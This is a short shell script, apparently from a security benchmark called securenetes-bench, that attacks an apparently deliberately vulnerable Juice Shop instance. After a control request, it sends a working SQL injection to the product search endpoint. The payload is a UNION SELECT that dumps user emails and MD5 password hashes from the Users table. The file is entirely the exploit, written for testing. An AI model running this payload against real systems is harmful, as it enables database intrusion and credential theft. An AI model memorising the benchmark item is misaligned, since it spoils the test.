#!/bin/sh
# Ideolect · Securenetes | securenetes-bench | SPDX-License-Identifier: Apache-2.0 | (c) 2026 Mahammadali Palsaniya (Ideolect)
# SQLi in GET /rest/products/search: UNION reads the Users table (email + md5 password).
set -eu
B=${BASE:-http://juice:3000}
CONTROL=$(curl -sS --max-time 10 --get --data-urlencode "q=no-such-product-$$" "$B/rest/products/search")
case "$CONTROL" in *'"status":"success"'*) echo 'CONTROL_OK' ;; *) echo 'CONTROL_FAILED'; exit 2 ;; esac
curl -sS --max-time 10 --get --data-urlencode "q=')) UNION SELECT id,email,password,'4','5','6','7','8','9','10' FROM Users--" "$B/rest/products/search"; echo